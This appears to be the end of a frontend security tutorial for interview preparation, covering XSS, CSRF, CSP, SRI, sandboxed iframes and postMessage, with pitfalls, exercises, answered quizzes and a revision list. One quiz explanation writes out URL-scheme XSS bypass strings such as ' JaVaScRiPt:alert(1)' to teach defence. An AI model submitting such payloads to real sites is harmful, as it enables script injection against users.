- **Sanitising on the server, then manipulating the result on the client.** Different parsers and later string edits create mutation XSS. Sanitise once, on the client, immediately before insertion.
- **Checking URLs with `startsWith` or a regex.** Whitespace, tabs and case variants bypass them. Parse with `new URL` and allowlist schemes.
- **`postMessage(data, '*')` and handlers that skip `event.origin`.** Any page can send messages to your window, and `'*'` sends your data to whatever document is currently in the frame.
- **`allow-scripts allow-same-origin` on same-origin content.** The sandbox can be removed from inside. Use a separate origin.
- **Assuming `SameSite` covers subdomains.** A compromised or user-controlled subdomain is "same-site". Add CSRF tokens or `Origin`/`Sec-Fetch-Site` checks for sensitive actions.
- **Adding SRI to an evergreen vendor URL.** It breaks on the vendor's next release, and someone removes it in a hurry. Pin and self-host, or isolate.
- **Putting secrets (API keys with write access) in frontend code.** Bundles are public. Proxy through a server.

## Interview perspective

Frontend security questions in system-design interviews usually come as part of a larger design ("design a comments system", "design an embeddable widget") or as a direct question ("how would you secure our SPA?"). Strong answers have a shape: state the threat model, then layer defences, then mention operations.

- *"Design an embeddable chat widget for customers' sites."* Talk about isolation in both directions: the widget runs in a cross-origin iframe so the host page cannot read conversations and the widget cannot read the host page; a small loader script with a stable, minimal surface (ideally versioned with SRI); `postMessage` with origin checks; no credentials in the host page.
- *"Users can write comments with formatting. How do you render them?"* Structured format (Markdown with raw HTML off, or editor JSON), component rendering, scheme allowlist for links, sanitiser if HTML exists, CSP as backstop, and rate limits and moderation as product controls.
- *"Where should we store the access token?"* Compare `HttpOnly` cookie plus BFF versus in-memory token, name what XSS can and cannot do in each, and name the CSRF defences the cookie option needs.
- Follow-up: *"We added a strict CSP and the marketing tags broke."* Report-only rollout, `'strict-dynamic'` for loader-based tags, page scoping, moving vendors server-side or into iframes.

## Practice

1. Take an app that stores a JWT in `localStorage` and calls APIs with `Authorization: Bearer`. Write a one-page migration plan to an `HttpOnly` cookie session with a BFF, listing which new defences you must add and which risk disappears.
2. Write a strict CSP for a Next.js-style app that loads its own chunks, one analytics loader and Stripe hosted fields. Decide which directives need which values and how you will roll it out.
3. Extend `safeHref` so that external links (different origin) are marked for a `rel="noopener noreferrer"` attribute and an "external link" indicator. Test it with five inputs.
4. A product manager asks to let users paste any embed code. Write the counter-proposal: which providers, how URLs map to iframes, which `sandbox` and `allow` values each gets.

```quiz
Q: Your session cookie is `HttpOnly; Secure; SameSite=Lax`. An attacker finds a stored XSS bug in your app. What can the injected script do?
- [ ] Nothing, because `HttpOnly` blocks all script access to the session
- [x] Make authenticated API calls from the victim's tab, but not read the cookie to reuse it elsewhere
- [ ] Read the cookie through `document.cookie` and replay it from another machine
- [ ] Only make GET requests, because `SameSite=Lax` blocks POST
> `HttpOnly` hides the cookie from `document.cookie`, so it cannot be exfiltrated and replayed. But the script runs in your origin, so its `fetch` calls are same-site requests and the browser attaches the cookie. `SameSite` limits cross-site requests only, so it does not restrict same-origin script.
```

```quiz
Q: Why does a strict CSP include `base-uri 'none'`?
- [ ] To stop the page from being framed
- [ ] To forbid all relative URLs in the page
- [x] To stop injected `<base>` tags from making relative script URLs load from the attacker's host
- [ ] To block `fetch` calls to other origins
> A `<base href>` changes how every relative URL resolves. A nonce-tagged script loaded by a relative path would then be fetched from the attacker's server while still carrying your nonce. Framing is `frame-ancestors`; outgoing requests are `connect-src`.
```

```quiz
Q: A vendor asks you to load `https://cdn.vendor.example/latest/widget.js` on your checkout page. Which design is most defensible?
- [ ] Add an SRI hash so the browser blocks changes
- [ ] Load it through the tag manager so marketing can manage it
- [x] Keep it off checkout, or run it in a cross-origin iframe, and track it in a third-party inventory with an owner
- [ ] Load it with `defer` so it runs after your code
> The `latest` URL changes whenever the vendor deploys, so an SRI hash would break the widget at their next release. A tag manager adds no isolation. `defer` changes timing, not trust. Keeping the script away from card inputs, or isolating it by origin, limits what a compromise can reach.
```

```quiz
Q: Why should a URL check use `new URL(raw).protocol` instead of `raw.startsWith('javascript:')`?
- [ ] `new URL` is faster
- [x] The browser ignores leading whitespace, embedded tabs and letter case in schemes, and `new URL` applies the same rules
- [ ] `startsWith` cannot handle relative URLs
- [ ] `new URL` removes dangerous query parameters
> Inputs such as `' JaVaScRiPt:alert(1)'` or `'java\tscript:alert(1)'` pass a naive prefix check but still run when clicked, because the browser's URL parser normalises them. Parsing with the same WHATWG algorithm and allowlisting schemes closes the gap.
```

## Quick revision {#quick-revision}

- Any script in your origin (XSS or third-party) has the user's full power; browsers isolate only between origins.
- XSS = data parsed as code. Use escape-by-default rendering; wrap the few raw-HTML sinks; consider Trusted Types.
- HTML escaping does not protect URLs (`javascript:`), script blocks, inline handlers or CSS.
- `HttpOnly` cookie: XSS can use but not steal the session. Token in JS: no CSRF, but XSS can read it.
- CSRF needs ambient credentials. Defences: explicit `SameSite`, no state change on `GET`, CSRF token or `Origin`/`Sec-Fetch-Site` check. Subdomains are same-site.
- Strict CSP: `script-src 'nonce-…' 'strict-dynamic'; object-src 'none'; base-uri 'none'`, plus `frame-ancestors`. Per-response nonce, or hashes for static pages. Roll out with Report-Only.
- Supporting headers: HSTS, `nosniff`, `Referrer-Policy`, `Permissions-Policy`, COOP, CORP; set once at the edge.
- SRI: `integrity` + `crossorigin` for pinned files; impossible for evergreen URLs.
- Sandbox: never `allow-scripts` + `allow-same-origin` on same-origin content. `postMessage`: exact origin, source check, shape validation, explicit target origin.
- Third parties: inventory, owner, page scoping, iframe or server-side where possible, CSP reports, change monitoring. Build side: lockfile, `npm ci`, reviewed updates, no secrets in bundles.
- User content: structured format first; `new URL` scheme allowlist; client-side allowlist sanitiser with no post-processing; separate origin for content that must run; build embed iframes yourself.

## Key takeaways {#key-takeaways}

- XSS and CSRF are mostly decided by architecture: the rendering model, where credentials live and whether they are ambient.
- Design in layers. Safe defaults prevent; CSP, `HttpOnly` and origin isolation contain when prevention fails.
- A strict, nonce-based CSP is worth far more than a long host allowlist, and it shapes how HTML is generated.
- A third-party script tag is a full delegation of trust; move vendor code toward iframes or the server, and govern what remains.
- SRI protects pinned files only; for code that changes, isolation and monitoring are the tools.
- Show user content through structured formats, parsed URLs and a client-side sanitiser, and isolate anything that must execute on a separate origin.
